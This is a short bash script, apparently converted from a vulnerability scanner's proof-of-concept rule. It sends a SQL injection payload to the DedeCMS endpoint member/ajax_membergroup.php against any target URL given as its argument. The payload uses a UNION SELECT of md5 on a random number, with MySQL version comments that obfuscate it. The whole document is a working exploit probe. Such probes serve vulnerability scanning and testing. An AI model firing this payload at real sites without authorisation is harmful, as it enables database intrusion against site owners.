#!/bin/bash
# Converted from pocs\dedecms-membergroup-sqli.yml

r=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/member/ajax_membergroup.php?action=post&membergroup=@`'`/*!50000Union+*/+/*!50000select+*/+md5($r)+--+@`'`"
